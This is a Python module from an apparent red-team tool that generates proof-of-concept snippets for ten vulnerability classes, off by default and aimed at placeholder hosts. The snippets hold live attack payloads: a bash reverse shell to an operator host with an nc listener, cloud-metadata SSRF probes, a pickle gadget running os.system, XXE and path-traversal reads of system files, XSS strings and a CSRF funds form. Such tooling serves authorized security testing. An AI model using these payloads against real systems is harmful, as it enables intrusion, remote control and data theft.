"""xuanjian.engines.redteam.poc_templates — parameterized PoC generators.

Each generator is a pure-string Python function returning a self-documenting
PoC snippet. Output is intentionally harmless: payloads target the generic
``example.com`` / ``10.0.0.x`` codename hosts and never include
real targets, secrets, or destructive primitives.

Generators are gated by ``Settings.enable_poc_gen`` (defaults to OFF). When
disabled, the engine yields a single info finding rather than material.
"""
from __future__ import annotations

from dataclasses import dataclass

# Default target placeholders — never customer-specific.
_DEFAULT_HOST = "10.0.0.x"
_DEFAULT_URL = "https://example.com/"


@dataclass(frozen=True)
class PocTemplate:
    """A single PoC template metadata + generator."""

    kind: str
    title: str
    cwe: str
    fn: callable  # type: ignore[type-arg]


def _sqli(target_url: str = _DEFAULT_URL, param: str = "id") -> str:
    return f"""# PoC: SQL Injection (CWE-89)
# Target: {target_url}  (codename — replace with in-scope URL only)
# Param:  {param}
# Honest label: SIMULATED — verify on authorized scope only.

import urllib.request, urllib.parse

payload = "' OR '1'='1' -- "
url = "{target_url}?{param}=" + urllib.parse.quote(payload)
# Expected signal: 200 OK with row dump, or boolean-blind divergence.
print("[*] GET", url)
# urllib.request.urlopen(url).read()  # commented — never run without auth
print("[*] Manual step: compare responses with `1=1` vs `1=0` payloads.")
"""


def _ssrf(target_url: str = _DEFAULT_URL, param: str = "url") -> str:
    return f"""# PoC: SSRF (CWE-918)
# Target: {target_url}
# Param:  {param}
# Probe internal endpoints & cloud metadata.

payloads = [
    "http://127.0.0.1:80/",
    "http://169.254.169.254/latest/meta-data/",   # AWS IMDS
    "http://[::1]:80/",
]
for p in payloads:
    full = "{target_url}?{param}=" + urllib.parse.quote(p)
    print("[*] GET", full)
print("[*] Manual step: inspect response body for internal headers / creds.")
"""


def _rce(target_host: str = _DEFAULT_HOST, port: int = 4444) -> str:
    return f"""# PoC: Remote Command Execution (CWE-78)
# Target host: {target_host}  (codename only)
# Listener: nc -lvnp {port}
# Payload must be adapted to the exact sink (system / exec / backtick).

# 1) start listener on operator side:
#    nc -lvnp {port}
# 2) trigger on target:
#    curl 'http://{target_host}/run?cmd=' \\
#      --data-urlencode 'cmd=bash -i >& /dev/tcp/<OPERATOR>/4444 0>&1'
print("[*] Adapt payload to sink; only run on authorized systems.")
"""


def _xxe(target_url: str = _DEFAULT_URL) -> str:
    return f"""# PoC: XML External Entity (CWE-611)
# Target: {target_url}
xml = '''<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<data>&xxe;</data>'''
print("[*] POST XML to", "{target_url}")
print(xml)
"""


def _deser(target_url: str = _DEFAULT_URL) -> str:
    return f"""# PoC: Insecure Deserialization (CWE-502)
# Target: {target_url}
# Java pickle / fastjson gadget — pick adapter.
import pickle, os, base64

class Chain:
    def __reduce__(self):
        return (os.system, ("id > /tmp/poc",))

blob = base64.b64encode(pickle.dumps(Chain())).decode()
print("[*] POST blob to", "{target_url}")
print(blob)
"""


def _traversal(target_url: str = _DEFAULT_URL, param: str = "file") -> str:
    return f"""# PoC: Path Traversal (CWE-22)
# Target: {target_url}  Param: {param}
payloads = [
    "../../../../etc/passwd",
    "..\\\\..\\\\..\\\\..\\\\windows\\\\win.ini",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
]
for p in payloads:
    print("[*]", "{target_url}?{param}=" + p)
"""


def _open_redirect(target_url: str = _DEFAULT_URL, param: str = "next") -> str:
    return f"""# PoC: Open Redirect (CWE-601)
# Target: {target_url}  Param: {param}
# Phishing relay URL — replace example.com with authorized test domain.
import urllib.parse
phish = "https://example.com/"
full = "{target_url}?{param}=" + urllib.parse.quote(phish)
print("[*]", full)
print("[*] Expect 30x Location to attacker host.")
"""


def _xss(target_url: str = _DEFAULT_URL, param: str = "q") -> str:
    return f"""# PoC: Reflected XSS (CWE-79)
# Target: {target_url}  Param: {param}
import urllib.parse
payloads = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "javascript:alert(1)",
]
for p in payloads:
    full = "{target_url}?{param}=" + urllib.parse.quote(p)
    print("[*]", full)
"""


def _csrf(target_url: str = _DEFAULT_URL) -> str:
    return f"""# PoC: CSRF (CWE-352)
# Target: {target_url}
# Host this on an authorized attacker-test domain and lure a victim session.
html = '''<form action="{target_url}" method="POST">
  <input type="hidden" name="amount" value="9999">
  <input type="submit" value="Click">
</form>'''
print(html)
"""


def _authz_bypass(target_url: str = _DEFAULT_URL) -> str:
    return f"""# PoC: Authz Bypass (CWE-306)
# Target: {target_url}
# Compare same request with and without Authorization header.
import httpx
r1 = httpx.get("{target_url}")
r2 = httpx.get("{target_url}", headers={{"Authorization": "Bearer <REDACTED>"}})
print("no-auth:", r1.status_code, "authed:", r2.status_code)
"""


# Registry of all PoC templates (~10 categories).
TEMPLATES: tuple[PocTemplate, ...] = (
    PocTemplate("sqli", "SQL Injection", "CWE-89", _sqli),
    PocTemplate("ssrf", "Server-Side Request Forgery", "CWE-918", _ssrf),
    PocTemplate("rce", "Remote Command Execution", "CWE-78", _rce),
    PocTemplate("xxe", "XML External Entity", "CWE-611", _xxe),
    PocTemplate("deser", "Insecure Deserialization", "CWE-502", _deser),
    PocTemplate("traversal", "Path Traversal", "CWE-22", _traversal),
    PocTemplate("redirect", "Open Redirect", "CWE-601", _open_redirect),
    PocTemplate("xss", "Reflected XSS", "CWE-79", _xss),
    PocTemplate("csrf", "Cross-Site Request Forgery", "CWE-352", _csrf),
    PocTemplate("authz", "Authorization Bypass", "CWE-306", _authz_bypass),
)


def list_kinds() -> list[str]:
    return [t.kind for t in TEMPLATES]


def render(kind: str, **kwargs) -> str | None:
    """Render a PoC template by kind; returns None if kind unknown."""
    for t in TEMPLATES:
        if t.kind == kind:
            try:
                return t.fn(**kwargs)
            except TypeError:
                return t.fn()
    return None


def render_all(**kwargs) -> dict[str, str]:
    """Render every template, returning {kind: poc_text}."""
    out: dict[str, str] = {}
    for t in TEMPLATES:
        try:
            out[t.kind] = t.fn(**kwargs)
        except TypeError:
            out[t.kind] = t.fn()
    return out


__all__ = ["PocTemplate", "TEMPLATES", "list_kinds", "render", "render_all"]
